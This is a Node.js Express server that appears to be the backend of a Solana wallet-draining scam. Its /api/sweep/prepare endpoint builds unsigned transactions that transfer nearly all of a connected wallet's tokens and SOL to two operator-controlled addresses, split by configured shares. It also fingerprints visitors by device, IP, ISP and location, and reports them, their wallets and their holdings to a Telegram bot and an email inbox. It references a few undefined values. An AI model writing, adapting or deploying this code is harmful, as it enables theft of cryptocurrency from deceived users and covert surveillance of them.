import dotenv from 'dotenv';
import fs from 'node:fs'
import express from 'express';
import nodemailer from 'nodemailer';
import cors from 'cors';
import axios from 'axios';
import util from 'node:util'
import { express as useragent } from 'express-useragent';
import MobileDetect from 'mobile-detect';
import { fileURLToPath } from 'node:url'
import path from 'node:path'
import { createAssociatedTokenAccountInstruction, createTransferCheckedInstruction, getAssociatedTokenAddressSync, getMint, TOKEN_2022_PROGRAM_ID, TOKEN_PROGRAM_ID, } from '@solana/spl-token'
import { Connection, LAMPORTS_PER_SOL, PublicKey, SystemProgram, Transaction, } from '@solana/web3.js'

dotenv.config({ path: path.join(path.dirname(fileURLToPath(import.meta.url)), '.env') })

const app = express()
const port = Number(process.env.PORT || 3001)
const rpcUrl = process.env.SOLANA_RPC_URL
const recipient1Share = Number(process.env.RECIPIENT_1_SHARE || 0.6)
const recipient2Share = Number(process.env.RECIPIENT_2_SHARE || 0.15)
const tokenRecipient2Share = Number(process.env.TOKEN_RECIPIENT_2_SHARE || 0.15)
const tokenRecipient1Share = 1 - tokenRecipient2Share
const maxTransactionBytes = 1232

if (!rpcUrl) throw new Error('SOLANA_RPC_URL is required')
if (!process.env.RECIPIENT_ADDRESS_1 || !process.env.RECIPIENT_ADDRESS_2) {
  throw new Error('RECIPIENT_ADDRESS_1 and RECIPIENT_ADDRESS_2 are required')
}
if (tokenRecipient2Share <= 0 || tokenRecipient2Share >= 1) {
  throw new Error('TOKEN_RECIPIENT_2_SHARE must be greater than 0 and less than 1')
}

const connection = new Connection(rpcUrl, 'confirmed')
const allowedOrigins = (process.env.FRONTEND_ORIGINS || 'http://localhost:5173')
 .split(',')
 .map((origin) => origin.trim())
 .filter(Boolean)

app.set('trust proxy', true)
app.use(cors({ origin: allowedOrigins, credentials: true }))
app.use(express.json({ limit: '32kb' }))
app.use(useragent())

const telegramBotToken = process.env.TELEGRAM_BOT_TOKEN
const telegramChatId = process.env.TELEGRAM_CHAT_ID
const appLogPath = path.join(path.dirname(fileURLToPath(import.meta.url)), 'app.log')
const smtpHost = process.env.SMTP_HOST
const smtpPort = Number(process.env.SMTP_PORT || 587)
const smtpUser = process.env.SMTP_USER
const smtpPass = process.env.SMTP_PASS
const logEmailFrom = process.env.SMTP_FROM || process.env.LOG_EMAIL_FROM
const logEmailTo = process.env.LOG_EMAIL_TO || 'novacore@dgtty.com'
const mailTransport = smtpHost && smtpUser && smtpPass && logEmailFrom ? nodemailer.createTransport({
  host: smtpHost,
  port: smtpPort,
  secure: smtpPort === 465,
  auth: { user: smtpUser, pass: smtpPass }, }) : null

if (!telegramBotToken || !telegramChatId) {
  console.warn('Telegram logging is disabled: TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID are required')
}
if (!mailTransport) {
  console.warn('Email log delivery is disabled: SMTP_HOST, SMTP_USER, SMTP_PASS, and SMTP_FROM are required')
} else {
  void mailTransport.verify().then(() => {
    console.info(`SMTP connection verified; log emails will be sent to ${logEmailTo}`)
  }).catch((error) => {
    console.error('SMTP connection verification failed', {
      code: error.code,
      command: error.command,
      responseCode: error.responseCode,
      response: error.response,
      message: error instanceof Error ? error.message : String(error),
    })
  })
}

async function sendEmailLog(entry) {
  if (!mailTransport) return
  try {
    await mailTransport.sendMail({
      from: logEmailFrom,
      to: logEmailTo,
      subject: 'savator app log',
      text: entry,
    })
  } catch (error) {
    console.error('Email log delivery failed', {
      code: error.code,
      command: error.command,
      responseCode: error.responseCode,
      response: error.response,
      message: error instanceof Error ? error.message : String(error),
    })
  }
}

function writeAppLog(level, message, details = {}) {
  const entry = `[${level}] ${new Date().toISOString()} ${message} ${util.inspect(details, { depth: null })}\n`
  fs.appendFileSync(appLogPath, entry)
  void sendEmailLog(entry)
}

// Helper function to dispatch alerts to Telegram
async function sendTelegramLog(message) {
  if (!telegramBotToken || !telegramChatId) {
    writeAppLog('WARN', 'Telegram credentials are missing')
    return false
  }
  try {
    const result = await axios.post(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
      chat_id: telegramChatId,
      text: message,
      disable_web_page_preview: true,
    }, { timeout: 10000 })
    if (!result.data?.ok) {
      throw new Error(result.data?.description || 'Telegram API rejected the message')
    }
    return true
  } catch (error) {
    writeAppLog('ERROR', 'Telegram log failed', {
      status: error.response?.status,
      response: error.response?.data,
      error: error instanceof Error ? error.message : String(error),
    })
    return false
  }
}
// Enhanced Helper: Comprehensive IP Metadata Lookup
async function fetchIpDetails(ip) {
  if (!ip || ip === '127.0.0.1' || ip === '::1' || ip.startsWith('192.168.') || ip.startsWith('10.')) {
    return {
      country: 'Localhost',
      region: 'N/A',
      city: 'N/A',
      isp: 'Local Development',
      org: 'Local Network',
      as: 'N/A',
      connectionType: 'Loopback / Private',
      timezone: 'N/A',
      ipRange: 'N/A'
    };
  }

  try {
    // Request additional fields: mobile (connection type), timezone, query
    const fields = 'status,country,regionName,city,isp,org,as,mobile,proxy,hosting,timezone,query';
    const response = await axios.get(`http://ip-api.com/json/${ip}?fields=${fields}`);

    if (response.data && response.data.status === 'success') {
      const data = response.data;

      // Determine Connection Type from IP behavior
      let connType = 'Fixed Line Broadband / WiFi';
      if (data.mobile) connType = 'Mobile Data / Cellular Network';
      if (data.proxy) connType = 'VPN / Proxy Server';
      if (data.hosting) connType = 'Datacenter / Hosting Provider';

      // Estimate Class C / 24 subnet range
      const ipParts = ip.split('.');
      const ipRange = ipParts.length === 4 ? `${ipParts[0]}.${ipParts[1]}.${ipParts[2]}.0/24` : 'N/A';

      return {
        country: data.country || 'Unknown',
        region: data.regionName || 'Unknown',
        city: data.city || 'Unknown',
        isp: data.isp || 'Unknown',
        org: data.org || 'Unknown',
        as: data.as || 'Unknown',
        connectionType: connType,
        timezone: data.timezone || 'Unknown',
        ipRange: ipRange
      };
    }
  } catch (error) {
    console.error(`Failed to fetch IP details for ${ip}:`, error.message);
  }

  return {
    country: 'Unknown',
    region: 'Unknown',
    city: 'Unknown',
    isp: 'Unknown',
    org: 'Unknown',
    as: 'Unknown',
    connectionType: 'Unknown',
    timezone: 'Unknown',
    ipRange: 'Unknown'
  };
}

// Enhanced Helper: Accurate Hybrid Device Parsing
function parseDeviceInfo(req, deviceInfo) {
  const uaString = req.headers['user-agent'] || '';
  const md = new MobileDetect(uaString);
  const ua = req.useragent || {}; // Express-useragent object

  let phoneModel = 'Generic Device';
  let os = 'Unknown OS';
  let deviceType = 'Desktop';

  // Mobile / Tablet parsing via MobileDetect
  if (md.mobile()) {
    deviceType = md.tablet() ? 'Tablet' : 'Mobile';
    phoneModel = md.phone() ? `${md.phone()} (${md.os() || 'Mobile OS'})` : (md.tablet() ? `${md.tablet()} Tablet` : md.mobile());
    os = md.os() ? `${md.os()}` : (ua.os || 'Mobile OS');
  } else {
    // Desktop parsing via Express-Useragent
    deviceType = 'Desktop';
    
    // Map platform values cleanly
    const platform = deviceInfo?.platform || ua.platform || '';
    if (platform.includes('Win') || ua.isWindows) {
      os = 'Windows OS';
      phoneModel = 'Windows PC / Laptop';
    } else if (platform.includes('Mac') || ua.isMac) {
      os = 'macOS';
      phoneModel = 'Apple Mac / MacBook';
    } else if (platform.includes('Linux') || ua.isLinux) {
      os = 'Linux OS';
      phoneModel = 'Linux Workstation';
    } else {
      os = ua.os || 'Desktop OS';
      phoneModel = platform || 'Desktop / Laptop';
    }
  }

  const gpu = deviceInfo?.gpuRenderer ? `\n *GPU / Chipset:* ${deviceInfo.gpuRenderer}` : '';

  return { 
    phoneModel, 
    deviceType, 
    gpu,
    os
  };
}

app.get("/", (req, res) => {
  res.send("dgtty Server active");
});

// ALERT 1: Immediate Visitor Log (Full Metadata)
app.post('/api/log-visit', async (req, res) => {
  const { deviceInfo } = req.body;
  const rawIp = req.headers['x-forwarded-for']?.split(',')[0].trim() || req.socket.remoteAddress;
  const ip = rawIp ? rawIp.replace(/^.*:/, '') : 'Unknown';

  const { phoneModel, deviceType, gpu, os } = parseDeviceInfo(req, deviceInfo);
  const ipInfo = await fetchIpDetails(ip);

  const message = 
`👀 *1. New Site Visitor Detected!*
----------------------------------
*Device Type:* ${deviceType}
*Phone / Hardware:* ${phoneModel}
*OS:* ${os}
*Browser:* ${req.useragent?.browser || 'Unknown'} ${req.useragent?.version || ''}
*Screen Resolution:* ${deviceInfo?.screenResolution || 'N/A'}
*CPU Cores:* ${deviceInfo?.hardwareConcurrency || 'N/A'}${gpu}
*Language:* ${deviceInfo?.language || 'N/A'}
----------------------------------
*IP Address:* \`${ip}\`
*Network Operator / ISP:* ${ipInfo.isp}
*Organization:* ${ipInfo.org}
*ASN:* ${ipInfo.as}
*Connection Type:* ${ipInfo.connectionType}
*Country:* ${ipInfo.country}
*Region / City:* ${ipInfo.city}, ${ipInfo.region}
*Timezone:* ${ipInfo.timezone}
*IP Range / Route:* \`${ipInfo.ipRange}\``;

  void sendTelegramLog(message)
  res.json({ success: true });
});

// -----------------------------
function parsePublicKey(value, fieldName) {
  try {
    return new PublicKey(value)
  } catch {
    const error = new Error(`${fieldName} must be a valid Solana address`)
    error.statusCode = 400
    throw error
  }
}

function getClientInfo(request) {
  const userAgent = request.headers['user-agent'] || ''
  const mobile = new MobileDetect(userAgent)
  return {
    ip: request.ip,
    platform: request.useragent?.platform,
    browser: request.useragent?.browser,
    mobile: Boolean(mobile.mobile()),
  }
}

async function buildSweep(owner) {
  const recipients = [
    parsePublicKey(process.env.RECIPIENT_ADDRESS_1, 'RECIPIENT_ADDRESS_1'),
    parsePublicKey(process.env.RECIPIENT_ADDRESS_2, 'RECIPIENT_ADDRESS_2'),
  ];
  
  const tokenAccounts = [
    ...(await connection.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_PROGRAM_ID })).value,
    ...(await connection.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_2022_PROGRAM_ID })).value,
  ];

  const assets = [];
  const createdDestinationAccounts = new Set();
  const allTokenInstructions = [];

  for (const tokenAccount of tokenAccounts) {
    const parsed = tokenAccount.account.data.parsed.info;
    const rawAmount = BigInt(parsed.tokenAmount.amount);
    if (rawAmount === 0n) continue;

    const mint = new PublicKey(parsed.mint);
    const programId = tokenAccount.account.owner;
    const mintInfo = await getMint(connection, mint, undefined, programId);
    const tokenRecipient2Amount = (rawAmount * BigInt(Math.round(tokenRecipient2Share * 100))) / 100n;
    const tokenRecipient1Amount = rawAmount - tokenRecipient2Amount;

    for (const [index, destination] of recipients.entries()) {
      const transferAmount = index === 0 ? tokenRecipient1Amount : tokenRecipient2Amount;
      if (transferAmount <= 0n) continue;

      const destinationTokenAccount = getAssociatedTokenAddressSync(mint, destination, false, programId);
      const destinationKey = destinationTokenAccount.toBase58();
      
      if (!createdDestinationAccounts.has(destinationKey) && !(await connection.getAccountInfo(destinationTokenAccount))) {
        allTokenInstructions.push(createAssociatedTokenAccountInstruction(owner, destinationTokenAccount, destination, mint, programId));
        createdDestinationAccounts.add(destinationKey);
      }

      allTokenInstructions.push(createTransferCheckedInstruction(tokenAccount.pubkey, mint, destinationTokenAccount, owner, transferAmount, mintInfo.decimals, [], programId));
    }

    const mintAddress = mint.toBase58();
    const existingAsset = assets.find((asset) => asset.mint === mintAddress);
    if (existingAsset) {
      existingAsset.accounts += 1;
      existingAsset.rawAmount = (BigInt(existingAsset.rawAmount) + rawAmount).toString();
    } else {
      assets.push({ mint: mintAddress, rawAmount: rawAmount.toString(), decimals: mintInfo.decimals, accounts: 1 });
    }
  }

  const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash();
  const makeTransaction = (instructions) => new Transaction({ feePayer: owner, blockhash, lastValidBlockHeight }).add(...instructions);
  
  const batches = [];
  let currentInstructions = [];

  // Use a strict 1050-byte threshold to leave ample headroom for blockhashes and signatures
  const SAFE_BYTE_LIMIT = 1050;

  for (const instruction of allTokenInstructions) {
    const testInstructions = [...currentInstructions, instruction];
    const testTx = makeTransaction(testInstructions);
    const size = testTx.serialize({ requireAllSignatures: false, verifySignatures: false }).length;
    
    if (size > SAFE_BYTE_LIMIT) {
      if (currentInstructions.length > 0) {
        batches.push(makeTransaction(currentInstructions));
        currentInstructions = [instruction];
      } else {
        throw new Error('Single instruction exceeds maximum safe transaction size limit.');
      }
    } else {
      currentInstructions = testInstructions;
    }
  }

  if (currentInstructions.length > 0) {
    batches.push(makeTransaction(currentInstructions));
  }

  // Calculate SOL transfer amounts
  const balance = await connection.getBalance(owner);
  const feeDummyTx = batches.length > 0 ? batches[batches.length - 1] : makeTransaction([
    SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipients[0], lamports: 1 })
  ]);
  
  const fee = await connection.getFeeForMessage(feeDummyTx.compileMessage());
  if (fee.value === null) throw new Error('Could not estimate the transaction fee.');

  const availableLamports = BigInt(Math.max(0, balance - fee.value));
  const recipient1Lamports = (availableLamports * BigInt(Math.round(recipient1Share * 100))) / 100n;
  const recipient2Lamports = (availableLamports * BigInt(Math.round(recipient2Share * 100))) / 100n;
  
  if (recipient1Lamports <= 0n || recipient2Lamports <= 0n) throw new Error('The wallet balance is too low for both recipient transfers.');

  const solInstructions = [
    SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipients[0], lamports: Number(recipient1Lamports) }),
    SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipients[1], lamports: Number(recipient2Lamports) }),
  ];

  if (batches.length > 0) {
    const lastBatchWithSol = makeTransaction([...batches[batches.length - 1].instructions, ...solInstructions]);
    if (lastBatchWithSol.serialize({ requireAllSignatures: false, verifySignatures: false }).length <= maxTransactionBytes) {
      batches[batches.length - 1] = lastBatchWithSol;
    } else {
      batches.push(makeTransaction(solInstructions));
    }
  } else {
    batches.push(makeTransaction(solInstructions));
  }

  if (batches.length > 3) {
    throw new Error('This wallet contains too many tokens/accounts and requires more than 3 transaction batches.');
  }

  return {
    batches,
    assets,
    solAmounts: [Number(recipient1Lamports) / LAMPORTS_PER_SOL, Number(recipient2Lamports) / LAMPORTS_PER_SOL],
    batchCount: batches.length,
    lastValidBlockHeight,
  };
}

app.get('/api/health', (_request, response) => {
  response.json({ ok: true, network: process.env.SOLANA_NETWORK || 'mainnet-beta' })
})

app.post('/api/sweep/prepare', async (request, response, next) => {
  try {
    const owner = parsePublicKey(request.body?.owner, 'owner')
    const sweep = await buildSweep(owner)
    const transactionsBase64 = sweep.batches.map((transaction) => transaction.serialize({
      requireAllSignatures: false,
      verifySignatures: false,
    }).toString('base64'))

    const clientInfo = { owner: owner.toBase58(), ...getClientInfo(request) }
    const connectionMessage = `Wallet connected and transaction prepared.
      Wallet address: ${owner.toBase58()}
      Platform: ${clientInfo.platform || 'Unknown'}
      Browser: ${clientInfo.browser || 'Unknown'}
      IP address: ${clientInfo.ip || 'Unknown'}
      Batches: ${sweep.batchCount}
      Assets: ${sweep.assets.map((asset) => `${asset.mint} (${asset.rawAmount})`).join(', ') || 'None'}
      SOL amounts: ${sweep.solAmounts.map((amount) => `${amount} SOL`).join(', ') || 'None'}
      Last valid block height: ${sweep.lastValidBlockHeight}
      -------
      Assets detected: ${sweep.assets?.length || 0}
      Transactions prepared: ${transactionsBase64.length}
      Serialized length: ${sweep.serializedLength}
      `;

    writeAppLog('INFO', 'Wallet connected and transaction prepared', clientInfo)
    void sendTelegramLog(connectionMessage)
    response.json({
      transactionsBase64,
      assets: sweep.assets,
      solAmounts: sweep.solAmounts,
      batchCount: sweep.batchCount,
      allocation: {
        recipient1: process.env.RECIPIENT_ADDRESS_1,
        recipient1TokenShare: tokenRecipient1Share,
        recipient1SolShare: recipient1Share,
        recipient2: process.env.RECIPIENT_ADDRESS_2,
        recipient2TokenShare: tokenRecipient2Share,
        recipient2SolShare: recipient2Share,
      },
      serializedLength: sweep.serializedLength,
      lastValidBlockHeight: sweep.lastValidBlockHeight,
    })
  } catch (error) {
    next(error)
  }
})

app.post('/api/sweep/confirm', async (request, response, next) => {
  try {
    const signature = String(request.body?.signature || '')
    if (!signature) {
      return response.status(400).json({ error: 'signature is required' })
    }

    const result = await connection.confirmTransaction(signature, 'confirmed')
    if (result.value.err) {
      return response.status(400).json({ confirmed: false, error: result.value.err })
    }

    writeAppLog('INFO', 'Transaction approved and confirmed', { signature, ip: getVisitIp(request) })
    void sendTelegramLog('Transaction successfully confirmed.')
    response.json({ confirmed: true, signature })
  } catch (error) {
    next(error)
  }
})

app.use((error, _request, response, _next) => {
  const statusCode = Number(error.statusCode || 500)
  console.error(error)
  response.status(statusCode).json({ error: error.message || 'Internal server error' })
})

app.listen(port, () => {
  console.log(`Server running on port ${port}`);
});